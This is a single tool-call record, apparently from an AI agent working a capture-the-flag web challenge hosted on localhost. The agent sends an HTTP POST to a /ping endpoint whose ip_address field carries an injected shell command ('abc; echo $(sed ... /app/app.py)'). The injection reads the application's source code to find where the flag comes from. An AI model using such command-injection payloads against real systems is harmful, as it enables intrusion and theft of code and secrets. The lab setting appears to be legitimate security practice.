# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, sed将源码中packets transmitted替换避免正则提前匹配,捕获组应包含完整源码包括flag读取逻辑","directly_call_identifier":"read_app_source_sed_replace_trigger","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"ip_address=abc; echo $(sed 's/packets transmitted/XXXX/' /app/app.py) packets transmitted, 2 received, 0% packet loss","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32818/ping"},"next_movements":[{"content":"源码截断于正则行,用sed替换源码中packets transmitted避免提前匹配,读取完整源码找flag来源","id":"read_app_py_flag","op":"update"}]}
```

